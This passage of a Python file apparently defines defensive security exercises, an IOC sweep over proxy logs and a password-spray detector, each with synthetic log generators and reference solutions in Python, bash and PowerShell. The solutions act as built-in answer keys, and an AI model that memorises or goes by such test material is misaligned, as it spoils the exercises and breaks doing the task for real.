           'with open("proxy.log") as f:\n    for line in f:\n        t, user, host, ip, size = line.split()\n        for i in iocs:\n'
           '            if i == host or i == ip:\n                hits[i] += 1\nfor i in iocs:\n    if hits[i]:\n        print(i, hits[i])'),
     ], "bash": [
         S("awk can read two files: while reading the first (NR==FNR) store the indicators; for the second, count matches on "
           "field 3 or 4. 'next' skips to the next line.",
           "awk 'NR==FNR {ioc[$1]=1; order[++n]=$1; next} ($3 in ioc) {hit[$3]++} ($4 in ioc) {hit[$4]++}\n"
           "     END {for (i=1; i<=n; i++) if (hit[order[i]]) print order[i], hit[order[i]]}' iocs.txt proxy.log"),
     ], "powershell": [
         S("Count in a hashtable, then walk the indicator list in order.",
           "$iocs = Get-Content iocs.txt | Where-Object { $_ }\n$hits = @{}\nGet-Content proxy.log | ForEach-Object {\n    $f = $_ -split ' '\n"
           "    foreach ($i in $iocs) {\n        if ($i -eq $f[2] -or $i -eq $f[3]) { $hits[$i] = 1 + $hits[$i] }\n    }\n}\n"
           "foreach ($i in $iocs) { if ($hits[$i]) { \"$i $($hits[$i])\" } }"),
     ]},
     why="An IOC sweep answers 'did anyone here talk to the bad stuff?' - the first question after a threat-intel report.")


def _spray(rng, p):
    n = int(p["N"])
    while True:
        lines, t = ["time,user,src_ip,result"], D.start_time(rng)
        sprayers = [D.public_ip(rng) for _ in range(rng.randint(1, 3))]
        targets = {s: rng.sample(D.STAFF, rng.randint(2, len(D.STAFF))) for s in sprayers}
        normal = [D.public_ip(rng) for _ in range(5)]
        events = []
        for s in sprayers:
            for u in targets[s]:
                events.append((u, s, "failure"))
        for _ in range(rng.randint(20, 40)):
            events.append((rng.choice(D.STAFF), rng.choice(normal), rng.choice(["success", "success", "success", "failure"])))
        rng.shuffle(events)
        fails = defaultdict(set)
        for u, ip, r in events:
            t += timedelta(seconds=rng.randint(5, 200))
            lines.append(f"{t:%Y-%m-%dT%H:%M:%S},{u},{ip},{r}")
            if r == "failure":
                fails[ip].add(u)
        counts = sorted(((ip, len(us)) for ip, us in fails.items() if len(us) >= n), key=lambda x: -x[1])
        if len({c for _, c in counts}) == len(counts):
            return {"signin.csv": D.text(lines)}, D.text(f"{ip} {c}" for ip, c in counts)


task("spray_detect", 6, "Password spray detector", "Detection logic", ["distinct counts", "sets", "CSV"],
     """signin.csv has columns  time,user,src_ip,result  (result is success or failure).
A password spray is ONE source trying MANY different accounts. For each src_ip, count the DISTINCT users it failed
against. Print  SRC_IP DISTINCT_USERS  for every IP with at least «N», most users first.""",
     _spray,
     {"python": [
         S("defaultdict(set) gives every new IP an empty set; adding a user that's already there does nothing - so a set "
           "counts DISTINCT users.",
           'import csv\nfrom collections import defaultdict\n\nusers = defaultdict(set)\nwith open("signin.csv", newline="") as f:\n'
           '    for row in csv.DictReader(f):\n        if row["result"] == "failure":\n            users[row["src_ip"]].add(row["user"])\nprint(dict(users))'),
         S("Sort IPs by the size of their set (len), biggest first; print those with at least «N».",
           'import csv\nfrom collections import defaultdict\n\nusers = defaultdict(set)\nwith open("signin.csv", newline="") as f:\n'
           '    for row in csv.DictReader(f):\n        if row["result"] == "failure":\n            users[row["src_ip"]].add(row["user"])\n'
           'for ip in sorted(users, key=lambda ip: -len(users[ip])):\n    if len(users[ip]) >= «N»:\n        print(ip, len(users[ip]))'),
     ], "bash": [
         S("Keep failures and print 'ip user' pairs; sort -u removes duplicate pairs (same user twice from one IP).",
           "awk -F, 'NR>1 && $4==\"failure\" {print $3, $2}' signin.csv | sort -u"),
         S("Now each line is one distinct (ip,user) pair: count lines per IP, filter, biggest first.",
           "awk -F, 'NR>1 && $4==\"failure\" {print $3, $2}' signin.csv | sort -u | awk '{print $1}' | uniq -c |\n"
           "  awk '$1 >= «N» {print $2, $1}' | sort -k2,2nr"),
     ], "powershell": [
         S("Import-Csv, keep failures, group by src_ip. Inside each group count the distinct users with Sort-Object -Unique.",
           "Import-Csv signin.csv | Where-Object { $_.result -eq 'failure' } | Group-Object src_ip | ForEach-Object {\n"
           "    [pscustomobject]@{ Ip = $_.Name; Users = @($_.Group.user | Sort-Object -Unique).Count }\n} |\n"
           "    Where-Object { $_.Users -ge «N» } | Sort-Object Users -Descending | ForEach-Object { \"$($_.Ip) $($_.Users)\" }"),
     ]},
     params=lambda rng: {"N": rng.choice([4, 5, 6])},
     why="Spraying stays under lockout limits (one try per account), so a per-account rule misses it. Count per source instead.")
